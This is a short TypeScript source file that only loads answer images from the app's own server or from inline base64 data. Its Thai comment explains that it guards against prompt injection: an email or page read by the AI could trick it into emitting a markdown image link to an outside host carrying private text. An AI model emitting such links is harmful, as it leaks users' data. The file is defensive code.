import { BASE } from './api.ts';

/**
 * รูปในคำตอบ: โหลดเฉพาะรูปที่ Kyber เก็บไว้เอง (เหมือนเว็บ) รูปจากที่อื่นไม่โหลด
 * เพราะอีเมลหรือหน้าเว็บที่ AI อ่านอาจหลอกให้เขียน ![](https://ที่อื่น/?ข้อความส่วนตัว) แค่แสดงรูปข้อมูลก็ออกไปแล้ว
 * uri ว่าง = ตัวแสดง Markdown แสดงแค่คำอธิบายรูป ไม่ส่งคำขอ
 */
export function imageSource(url: string, token: string | null): { uri: string; headers?: Record<string, string> } {
  if (/^\/api\/img\/(?!.*\.\.)[\w/.-]+$/.test(url)) return { uri: BASE + url, ...(token ? { headers: { authorization: 'Bearer ' + token } } : {}) };
  if (/^data:image\/(png|jpeg|webp);base64,[\w+/=]+$/.test(url)) return { uri: url };
  return { uri: '' };
}
